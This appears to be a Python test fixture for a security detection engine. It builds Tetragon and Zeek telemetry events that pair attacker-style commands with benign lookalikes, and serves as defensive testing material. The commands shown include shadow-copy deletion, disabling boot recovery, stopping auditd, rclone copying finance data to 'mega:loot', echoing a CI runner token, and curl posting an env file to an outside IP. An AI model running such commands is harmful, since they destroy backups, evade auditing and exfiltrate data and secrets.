from __future__ import annotations

from typing import Any

from athena.telemetry.normalise import normalise_batch

TIME = "2026-12-20T10:13:43.312580678Z"


def tetragon_exec(
    binary: str,
    arguments: str,
    *,
    parent: str = "/bin/bash",
    parent_arguments: str | None = None,
    cwd: str = "/",
    node: str = "web-01",
    time: str = TIME,
    pid: int = 52699,
) -> dict[str, Any]:
    parent_process: dict[str, Any] = {"pid": 52698, "uid": 0, "binary": parent, "tid": 52698}
    if parent_arguments:
        parent_process["arguments"] = parent_arguments
    return {
        "process_exec": {
            "process": {
                "exec_id": f"exec-{pid}",
                "pid": pid,
                "uid": 0,
                "cwd": cwd,
                "binary": binary,
                "arguments": arguments,
                "tid": pid,
            },
            "parent": parent_process,
        },
        "node_name": node,
        "time": time,
    }


def tetragon_write(path: str, binary: str, *, node: str = "runner-01", time: str = TIME):
    return {
        "process_kprobe": {
            "process": {"exec_id": "exec-w", "pid": 7100, "uid": 1001, "binary": binary},
            "function_name": "security_file_permission",
            "args": [{"file_arg": {"path": path}}, {"int_arg": 2}],
            "policy_name": "workflow-writes",
        },
        "node_name": node,
        "time": time,
    }


def zeek_dns(query: str, *, ts: float = 1797762067.5519) -> dict[str, Any]:
    return {
        "_path": "dns",
        "_system_name": "zeek-01",
        "ts": ts,
        "uid": "CmES5u32sYpV7JYN",
        "id.orig_h": "10.0.4.17",
        "id.orig_p": 40991,
        "id.resp_h": "10.0.0.2",
        "id.resp_p": 53,
        "proto": "udp",
        "query": query,
        "qtype_name": "A",
        "rcode_name": "NOERROR",
    }


def documents(fmt: str, records: list[dict[str, Any]]) -> list[dict[str, Any]]:
    batch = normalise_batch(fmt, records)
    assert batch.records_rejected == 0
    return [event.to_ocsf() for event in batch.events]


RUNNER = "/home/runner/actions-runner/bin/Runner.Worker"

CASES: dict[str, tuple[tuple[str, dict[str, Any]], tuple[str, dict[str, Any]]]] = {
    "6b1d3c2e-5a0f-4e7b-9d61-0c8a2f4e1a01": (
        ("tetragon", tetragon_exec("/usr/bin/vssadmin", "delete shadows /all /quiet")),
        ("tetragon", tetragon_exec("/usr/bin/vssadmin", "list shadows")),
    ),
    "6b1d3c2e-5a0f-4e7b-9d61-0c8a2f4e1a02": (
        ("tetragon", tetragon_exec("/usr/bin/bcdedit", "/set {default} recoveryenabled No")),
        ("tetragon", tetragon_exec("/usr/bin/bcdedit", "/enum {default}")),
    ),
    "6b1d3c2e-5a0f-4e7b-9d61-0c8a2f4e1a03": (
        ("tetragon", tetragon_exec("/usr/bin/systemctl", "stop auditd")),
        ("tetragon", tetragon_exec("/usr/bin/systemctl", "status auditd")),
    ),
    "6b1d3c2e-5a0f-4e7b-9d61-0c8a2f4e1a04": (
        ("tetragon", tetragon_exec("/usr/bin/7z", "a -pS3cret -mhe=on /tmp/stage.7z /srv/finance")),
        ("tetragon", tetragon_exec("/usr/bin/7z", "a /tmp/logs.7z /var/log/app")),
    ),
    "6b1d3c2e-5a0f-4e7b-9d61-0c8a2f4e1a05": (
        ("tetragon", tetragon_exec("/usr/bin/rclone", "copy /srv/finance mega:loot --transfers 8")),
        ("tetragon", tetragon_exec("/usr/bin/rclone", "version")),
    ),
    "6b1d3c2e-5a0f-4e7b-9d61-0c8a2f4e1a06": (
        ("tetragon", tetragon_exec("/usr/bin/psexec", "\\\\fs-02 -accepteula -s cmd.exe")),
        ("tetragon", tetragon_exec("/usr/bin/psexec", "-h")),
    ),
    "6b1d3c2e-5a0f-4e7b-9d61-0c8a2f4e1a07": (
        (
            "tetragon",
            tetragon_write("/home/runner/work/app/app/.github/workflows/ci.yml", "/usr/bin/node"),
        ),
        (
            "tetragon",
            tetragon_write("/home/runner/work/app/app/.github/workflows/ci.yml", "/usr/bin/git"),
        ),
    ),
    "6b1d3c2e-5a0f-4e7b-9d61-0c8a2f4e1a08": (
        (
            "tetragon",
            tetragon_exec("/usr/bin/sh", "-c echo $ACTIONS_RUNTIME_TOKEN | base64", parent=RUNNER),
        ),
        ("tetragon", tetragon_exec("/usr/bin/sh", "-c echo $GITHUB_SHA", parent=RUNNER)),
    ),
    "6b1d3c2e-5a0f-4e7b-9d61-0c8a2f4e1a09": (
        (
            "tetragon",
            tetragon_exec(
                "/usr/bin/curl", "-s -d @/tmp/env.txt https://198.51.100.7/c", parent=RUNNER
            ),
        ),
        (
            "tetragon",
            tetragon_exec(
                "/usr/bin/curl", "-fsSL https://github.com/cli/cli/releases", parent=RUNNER
            ),
        ),
    ),
    "6b1d3c2e-5a0f-4e7b-9d61-0c8a2f4e1a10": (
        ("zeek", zeek_dns("abc123.webhook.site")),
        ("zeek", zeek_dns("webhook.site.example.com")),
    ),
}


DETECTION_JOBS = ("detect.batch", "investigate.detection")


def clear_detection_side_effects(engine, *, batch_keys: tuple[str, ...] = ()) -> None:
    from sqlalchemy import text
    from sqlalchemy.orm import Session

    with Session(engine) as s:
        s.execute(text("DELETE FROM job WHERE kind IN ('detect.batch', 'investigate.detection')"))
        if batch_keys:
            s.execute(
                text("DELETE FROM job WHERE kind = 'ingest.telemetry' AND key = ANY(:keys)"),
                {"keys": list(batch_keys)},
            )
        s.execute(text("DELETE FROM notification WHERE kind = 'finding.detection'"))
        s.commit()
